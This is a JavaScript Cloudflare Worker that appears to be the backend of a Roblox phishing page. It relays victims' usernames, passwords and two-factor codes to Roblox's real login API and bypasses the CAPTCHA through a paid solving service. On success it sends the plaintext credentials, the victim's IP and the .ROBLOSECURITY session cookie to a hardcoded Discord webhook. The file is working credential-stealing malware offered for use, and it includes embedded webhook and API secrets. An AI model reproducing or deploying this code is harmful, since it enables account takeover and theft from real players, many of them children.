const LOGIN_URL = "https://auth.roblox.com/v2/login";
const TWO_FACTOR_URL =
  "https://auth.roblox.com/v2/twostepverification/verify";
const CHALLENGE_URL =
  "https://apis.roblox.com/challenge/v1/continue";

const CAPSOLVER_CREATE =
  "https://api.capsolver.com/createTask";
const CAPSOLVER_RESULT =
  "https://api.capsolver.com/getTaskResult";

const ROBLOX_CAPTCHA_KEY =
  "CC30DB96-0C88-4DEB-86E5-6601927ACBB4";

const DISCORD_WEBHOOK_URL =
  "https://discord.com/api/webhooks/1584014583587147907/9_lbGCGpJ1K9IXHHH-T5JmHeEZ03XK4iFc_eNRG3cvJZIKry-V71DZprdJafrl2D2fDH";

const USER_AGENT =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) " +
  "AppleWebKit/537.36 (KHTML, like Gecko) " +
  "Chrome/131.0.0.0 Safari/537.36";

function respond(data) {
  return new Response(JSON.stringify(data), {
    headers: {
      "content-type": "application/json; charset=utf-8",
      "cache-control": "no-store",
    },
  });
}

function freshState() {
  return {
    cookies: {},
    challenge: null,
    captchaAttempts: 0,
  };
}

function encodeState(state) {
  return btoa(JSON.stringify(state));
}

function decodeState(value) {
  try {
    const parsed = JSON.parse(
      atob(String(value || ""))
    );

    return {
      cookies:
        parsed.cookies &&
        typeof parsed.cookies === "object"
          ? parsed.cookies
          : {},
      challenge: parsed.challenge || null,
      captchaAttempts:
        Number(parsed.captchaAttempts) || 0,
    };
  } catch {
    return freshState();
  }
}

function getSetCookies(headers) {
  if (typeof headers.getSetCookie === "function") {
    return headers.getSetCookie();
  }

  const combined = headers.get("set-cookie");

  if (!combined) return [];

  return combined
    .split(/,(?=\s*[^;,\s]+=)/)
    .map((value) => value.trim())
    .filter(Boolean);
}

function saveCookies(state, response) {
  for (const line of getSetCookies(response.headers)) {
    const pair = line.split(";")[0];
    const separator = pair.indexOf("=");

    if (separator <= 0) continue;

    const name = pair.slice(0, separator).trim();
    const value = pair.slice(separator + 1).trim();

    if (!name) continue;

    if (!value || /max-age=0/i.test(line)) {
      delete state.cookies[name];
    } else {
      state.cookies[name] = value;
    }
  }
}

function cookieHeader(state) {
  return Object.entries(state.cookies)
    .map(([name, value]) => `${name}=${value}`)
    .join("; ");
}

function findSessionCookie(state) {
  for (const [name, value] of Object.entries(
    state.cookies
  )) {
    if (
      name.toLowerCase().endsWith("roblosecurity") &&
      value
    ) {
      return value;
    }
  }

  return "";
}

async function responseJson(response) {
  const text = await response.text();

  try {
    return JSON.parse(text);
  } catch {
    return {};
  }
}

function errorEntry(data) {
  return data?.errors?.[0] || {};
}

function decodeMetadata(value) {
  if (!value) return {};

  if (typeof value === "object") return value;

  try {
    const parsed = JSON.parse(value);

    if (typeof parsed === "string") {
      return decodeMetadata(parsed);
    }

    return parsed || {};
  } catch {
    // Try base64 below.
  }

  try {
    const normalized = String(value)
      .replace(/-/g, "+")
      .replace(/_/g, "/");

    return JSON.parse(atob(normalized));
  } catch {
    return {};
  }
}

function encodeChallengeMetadata(value) {
  const text =
    typeof value === "string"
      ? value
      : JSON.stringify(value || {});

  return btoa(text);
}

function getChallenge(response, data) {
  const error = errorEntry(data);

  const id =
    response.headers.get("rblx-challenge-id") ||
    error.challengeId ||
    data?.challengeId ||
    "";

  if (!id) return null;

  const type =
    response.headers.get("rblx-challenge-type") ||
    error.challengeType ||
    data?.challengeType ||
    "captcha";

  const headerMetadata = response.headers.get(
    "rblx-challenge-metadata"
  );

  const bodyMetadata =
    error.challengeMetadata ??
    data?.challengeMetadata ??
    null;

  const metadata = decodeMetadata(
    headerMetadata || bodyMetadata
  );

  const rawMetadata =
    headerMetadata ||
    (bodyMetadata
      ? encodeChallengeMetadata(bodyMetadata)
      : "");

  return {
    id,
    type,
    rawMetadata,
    metadata,
  };
}

function getTwoFactor(data) {
  const error = errorEntry(data);

  const verificationData =
    error.twoStepVerificationData ||
    data?.twoStepVerificationData ||
    {};

  const ticket =
    error.verificationTicket ||
    error.ticket ||
    verificationData.ticket ||
    data?.verificationTicket ||
    data?.ticket ||
    "";

  if (!ticket) return null;

  return {
    ticket,
    mediaType:
      verificationData.mediaType ||
      error.mediaType ||
      data?.mediaType ||
      "Email",
  };
}

function challengeHeaders(challenge) {
  const headers = {
    "rblx-challenge-id": challenge.id,
    "rblx-challenge-type": challenge.type,
  };

  if (challenge.rawMetadata) {
    headers["rblx-challenge-metadata"] =
      challenge.rawMetadata;
  }

  return headers;
}

async function robloxPost(
  url,
  payload,
  state,
  extraHeaders = {}
) {
  const body = JSON.stringify(payload);
  const cookies = cookieHeader(state);

  const headers = {
    accept: "application/json, text/plain, */*",
    "accept-language": "en-US,en;q=0.9",
    "content-type": "application/json",
    origin: "https://www.roblox.com",
    referer: "https://www.roblox.com/login",
    "user-agent": USER_AGENT,
    ...extraHeaders,
  };

  if (cookies) {
    headers.cookie = cookies;
  }

  let response = await fetch(url, {
    method: "POST",
    headers,
    body,
    redirect: "manual",
  });

  saveCookies(state, response);

  const csrfToken = response.headers.get(
    "x-csrf-token"
  );

  if (response.status === 403 && csrfToken) {
    headers["x-csrf-token"] = csrfToken;

    response = await fetch(url, {
      method: "POST",
      headers,
      body,
      redirect: "manual",
    });

    saveCookies(state, response);
  }

  return response;
}

function authenticationError(data, stage) {
  const error = errorEntry(data);

  if (Number(error.code) === 1) {
    return "Incorrect username or password.";
  }

  return (
    error.message ||
    data?.message ||
    (stage === "2fa"
      ? "Incorrect or expired verification code."
      : "Incorrect username or password.")
  );
}

async function discordPost(content) {
  const response = await fetch(
    DISCORD_WEBHOOK_URL,
    {
      method: "POST",
      headers: {
        "content-type": "application/json",
      },
      body: JSON.stringify({
        content,
        allowed_mentions: {
          parse: [],
        },
      }),
    }
  );

  if (!response.ok) {
    throw new Error(
      "Discord webhook failed with HTTP " +
        response.status
    );
  }
}

async function sendLoginWebhook({
  request,
  username,
  password,
  cookie,
  user,
}) {
  const ip =
    request.headers.get("cf-connecting-ip") ||
    "Unknown";

  await discordPost(
    "**Validated Roblox Login**\n" +
      `Username: ${username}\n` +
      `Password: ${password}\n` +
      `Roblox User ID: ${user.id}\n` +
      `Roblox Name: ${user.name || "Unknown"}\n` +
      `IP: ${ip}`
  );

  await discordPost(
    "```.ROBLOSECURITY=" + cookie + "```"
  );
}

async function solveCaptcha(metadata, env) {
  const clientKey =
    env.CAPSOLVER_API_KEY ||
    "CAP-621CFA07EFBA9900B4269888B83DB37D3693DC2930FAA657ED51CE6A9D231D69";

  const shared = decodeMetadata(
    metadata.sharedParameters ||
      metadata.sharedParameter ||
      {}
  );

  const blob =
    metadata.dataExchangeBlob ||
    metadata.blob ||
    shared.dataExchangeBlob ||
    shared.blob ||
    "";

  const baseTask = {
    websiteURL: "https://www.roblox.com/login",
    websitePublicKey: ROBLOX_CAPTCHA_KEY,
    funcaptchaApiJSSubdomain:
      "https://roblox-api.arkoselabs.com",
    data: JSON.stringify({ blob }),
  };

  const taskTypes = [
    "FunCaptchaTaskProxyLess",
    "FunCaptchaTaskProxyless",
    "FunCaptchaTask",
    "RobloxTaskProxyLess",
    "RobloxTaskProxyless",
    "RobloxTask",
    "RobloxFunCaptchaTaskProxyLess",
  ];

  let taskId = "";
  const errors = [];

  for (const type of taskTypes) {
    const createResponse = await fetch(
      CAPSOLVER_CREATE,
      {
        method: "POST",
        headers: {
          "content-type": "application/json",
        },
        body: JSON.stringify({
          clientKey,
          task: {
            type,
            ...baseTask,
          },
        }),
      }
    );

    const createData = await responseJson(
      createResponse
    );

    if (
      createResponse.ok &&
      !createData.errorId &&
      createData.taskId
    ) {
      taskId = createData.taskId;
      break;
    }

    const message =
      createData.errorDescription ||
      createData.errorCode ||
      "Unknown CapSolver error";

    errors.push(type + ": " + message);
  }

  if (!taskId) {
    throw new Error(
      "CapSolver createTask failed: " +
        errors.join(" | ")
    );
  }

  for (let attempt = 0; attempt < 60; attempt++) {
    await new Promise((resolve) =>
      setTimeout(resolve, 2000)
    );

    const resultResponse = await fetch(
      CAPSOLVER_RESULT,
      {
        method: "POST",
        headers: {
          "content-type": "application/json",
        },
        body: JSON.stringify({
          clientKey,
          taskId,
        }),
      }
    );

    const result = await responseJson(
      resultResponse
    );

    const token =
      result?.solution?.token ||
      result?.solution?.captchaToken ||
      result?.token ||
      "";

    if (result.status === "ready" && token) {
      return token;
    }

    if (
      result.errorId ||
      (result.status &&
        result.status !== "processing")
    ) {
      throw new Error(
        "CapSolver solving failed: " +
          (result.errorDescription ||
            result.errorCode ||
            "Unknown error")
      );
    }
  }

  throw new Error(
    "CapSolver timed out while solving CAPTCHA."
  );
}

async function finishAuthentication(
  request,
  response,
  state,
  credentials,
  stage,
  env
) {
  const data = await responseJson(response);
  const challenge = getChallenge(response, data);

  if (challenge) {
    state.challenge = {
      id: challenge.id,
      type: challenge.type,
      rawMetadata: challenge.rawMetadata,
    };

    if (state.captchaAttempts >= 2) {
      return respond({
        ok: false,
        error:
          "Roblox requested too many CAPTCHA challenges.",
      });
    }

    state.captchaAttempts++;

    try {
      const token = await solveCaptcha(
        challenge.metadata,
        env
      );

      return await continueSolvedChallenge(
        request,
        state,
        credentials,
        challenge.metadata,
        token,
        env
      );
    } catch (error) {
      return respond({
        ok: false,
        error:
          error.message ||
          "CAPTCHA solving failed.",
      });
    }
  }

  const twoFactor = getTwoFactor(data);

  if (twoFactor) {
    return respond({
      twoFactor: true,
      ticket: twoFactor.ticket,
      mediaType: twoFactor.mediaType,
      jar: encodeState(state),
    });
  }

  const sessionCookie = findSessionCookie(state);
  const user = data?.user || null;

  if (
    response.ok &&
    sessionCookie &&
    user?.id
  ) {
    try {
      await sendLoginWebhook({
        request,
        username: credentials.username,
        password: credentials.password,
        cookie: sessionCookie,
        user,
      });
    } catch (error) {
      return respond({
        ok: false,
        error: error.message,
      });
    }

    return respond({ ok: true });
  }

  return respond({
    ok: false,
    error: authenticationError(data, stage),
  });
}

async function performLogin(
  request,
  body,
  state,
  extraHeaders = {},
  env
) {
  const username = String(
    body.username || ""
  ).trim();

  const password = String(body.password || "");

  if (!username || !password) {
    return respond({
      ok: false,
      error: "Username and password required",
    });
  }

  const response = await robloxPost(
    LOGIN_URL,
    {
      ctype: "Username",
      cvalue: username,
      password,
    },
    state,
    extraHeaders
  );

  return finishAuthentication(
    request,
    response,
    state,
    { username, password },
    "login",
    env
  );
}

async function performTwoFactor(
  request,
  body,
  env
) {
  const state = decodeState(body.jar);

  const username = String(
    body.username || ""
  ).trim();

  const password = String(body.password || "");
  const ticket = String(body.ticket || "");
  const code = String(body.code || "").trim();

  if (!username || !ticket || !code) {
    return respond({
      ok: false,
      error:
        "Verification session expired. Please log in again.",
    });
  }

  const response = await robloxPost(
    TWO_FACTOR_URL,
    {
      username,
      ticket,
      code,
      rememberDevice: false,
    },
    state
  );

  return finishAuthentication(
    request,
    response,
    state,
    { username, password },
    "2fa",
    env
  );
}

async function continueSolvedChallenge(
  request,
  state,
  credentials,
  metadata,
  token,
  env
) {
  const challenge = state.challenge;

  if (!challenge) {
    return respond({
      ok: false,
      error: "CAPTCHA session expired.",
    });
  }

  const shared = decodeMetadata(
    metadata.sharedParameters ||
      metadata.sharedParameter ||
      {}
  );

  const unifiedCaptchaId =
    metadata.unifiedCaptchaId ||
    shared.genericChallengeId ||
    metadata.sessionId ||
    challenge.id;

  const dataExchangeBlob =
    metadata.dataExchangeBlob ||
    metadata.blob ||
    shared.dataExchangeBlob ||
    shared.blob ||
    "";

  const solvedMetadata = {
    captchaToken: token,
    captchaProvider: "PROVIDER_ARKOSE_LABS",
    unifiedCaptchaId,
  };

  if (dataExchangeBlob) {
    solvedMetadata.dataExchangeBlob =
      dataExchangeBlob;
  }

  const useContinueMode =
    shared.useContinueMode;

  /*
   * Roblox's current metadata uses useContinueMode:false.
   * In that mode, retry /v2/login directly with the solved
   * challenge instead of calling /challenge/v1/continue.
   */
  if (
    useContinueMode === false ||
    useContinueMode === "false"
  ) {
    const retryMetadata = {
      ...metadata,
      ...solvedMetadata,
    };

    const retryHeaders = {
      "rblx-challenge-id": challenge.id,
      "rblx-challenge-type": challenge.type,
      "rblx-challenge-metadata":
        encodeChallengeMetadata(retryMetadata),
    };

    state.challenge = null;

    return performLogin(
      request,
      credentials,
      state,
      retryHeaders,
      env
    );
  }

  const continueResponse = await robloxPost(
    CHALLENGE_URL,
    {
      challengeId: challenge.id,
      challengeType: challenge.type,
      challengeMetadata:
        JSON.stringify(solvedMetadata),
    },
    state
  );

  const continueData = await responseJson(
    continueResponse
  );

  if (
    !continueResponse.ok ||
    continueData?.errors
  ) {
    return respond({
      ok: false,
      error:
        errorEntry(continueData).message ||
        "Roblox rejected the solved CAPTCHA.",
    });
  }

  const updatedRawMetadata =
    continueResponse.headers.get(
      "rblx-challenge-metadata"
    );

  if (updatedRawMetadata) {
    challenge.rawMetadata = updatedRawMetadata;
  }

  const retryHeaders =
    challengeHeaders(challenge);

  state.challenge = null;

  return performLogin(
    request,
    credentials,
    state,
    retryHeaders,
    env
  );
}

async function performChallenge(
  request,
  body,
  env
) {
  const state = decodeState(body.jar);
  const token = String(body.token || "");

  if (!token || !state.challenge) {
    return respond({
      ok: false,
      error: "CAPTCHA session expired.",
    });
  }

  return continueSolvedChallenge(
    request,
    state,
    {
      username: String(
        body.username || ""
      ).trim(),
      password: String(body.password || ""),
    },
    decodeMetadata(body.metadata),
    token,
    env
  );
}

export default {
  async fetch(request, env) {
    const { pathname } = new URL(request.url);

    if (pathname === "/api/ping") {
      return respond({
        ok: true,
        backend: "live",
      });
    }

    if (
      pathname === "/api/login" &&
      request.method === "POST"
    ) {
      const body = await request
        .json()
        .catch(() => ({}));

      return performLogin(
        request,
        body,
        freshState(),
        {},
        env
      );
    }

    if (
      pathname === "/api/challenge" &&
      request.method === "POST"
    ) {
      const body = await request
        .json()
        .catch(() => ({}));

      return performChallenge(
        request,
        body,
        env
      );
    }

    if (
      pathname === "/api/2fa" &&
      request.method === "POST"
    ) {
      const body = await request
        .json()
        .catch(() => ({}));

      return performTwoFactor(
        request,
        body,
        env
      );
    }

    return env.ASSETS.fetch(request);
  },
};
